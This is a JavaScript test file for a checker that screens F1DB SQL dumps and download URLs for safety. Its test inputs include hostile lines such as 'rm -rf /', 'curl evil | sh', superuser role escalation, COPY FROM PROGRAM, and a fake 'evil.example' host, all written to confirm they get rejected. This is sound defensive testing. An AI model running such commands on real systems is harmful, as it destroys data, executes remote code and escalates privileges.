import assert from "node:assert/strict";
import { describe, it } from "node:test";
import { assertGithubDownloadUrl, checkDumpSafety } from "./f1db-update.mjs";

describe("checkDumpSafety", () => {
  it("accepts a plain F1DB dump", () => {
    const sql = 'DROP TABLE IF EXISTS "driver";\nCREATE TABLE "driver" (\n "id" varchar(100)\n);\nINSERT INTO "driver" ("id") VALUES (\'x\');\n';
    const { problems, counts } = checkDumpSafety(sql);
    assert.deepEqual(problems, []);
    assert.deepEqual(counts, { "DROP TABLE": 1, "CREATE TABLE": 1, "INSERT INTO": 1 });
  });

  it("rejects psql meta-commands and dangerous statements", () => {
    const sql = "\\! rm -rf /\nALTER ROLE postgres SUPERUSER;\nDROP SCHEMA f1lab CASCADE;\nCOPY x FROM PROGRAM 'id';\n";
    assert.equal(checkDumpSafety(sql).problems.length, 4);
  });

  it("ignores keywords inside inserted values", () => {
    const sql = "INSERT INTO \"driver\" (\"name\") VALUES ('GRANT ALTER ROLE');\n";
    assert.deepEqual(checkDumpSafety(sql).problems, []);
  });

  it("rejects meta-commands and statements that follow another statement on the same line", () => {
    const sql = "INSERT INTO \"driver\" VALUES ('x'); \\! curl evil | sh\nINSERT INTO \"a\" VALUES (1); CREATE FUNCTION f() RETURNS int AS 'select 1' LANGUAGE sql;\n";
    const { problems } = checkDumpSafety(sql);
    assert.ok(problems.some((p) => p.includes("meta-command")));
    assert.ok(problems.some((p) => p.includes("CREATE FUNCTION")));
  });

  it("rejects multi-line COPY ... PROGRAM and DO blocks", () => {
    const sql = "COPY x\nFROM\nPROGRAM 'id';\nDO $$ BEGIN PERFORM 1; END $$;\n";
    const { problems } = checkDumpSafety(sql);
    assert.ok(problems.some((p) => p.includes("COPY")));
    assert.ok(problems.some((p) => p.includes("dollar-quoted")));
  });
});

describe("assertGithubDownloadUrl", () => {
  it("accepts GitHub release hosts only", () => {
    assert.ok(assertGithubDownloadUrl("https://github.com/f1db/f1db/releases/download/v1/f1db.tgz"));
    assert.throws(() => assertGithubDownloadUrl("https://evil.example/f1db.tgz"));
    assert.throws(() => assertGithubDownloadUrl("http://github.com/f1db.tgz"));
  });
});
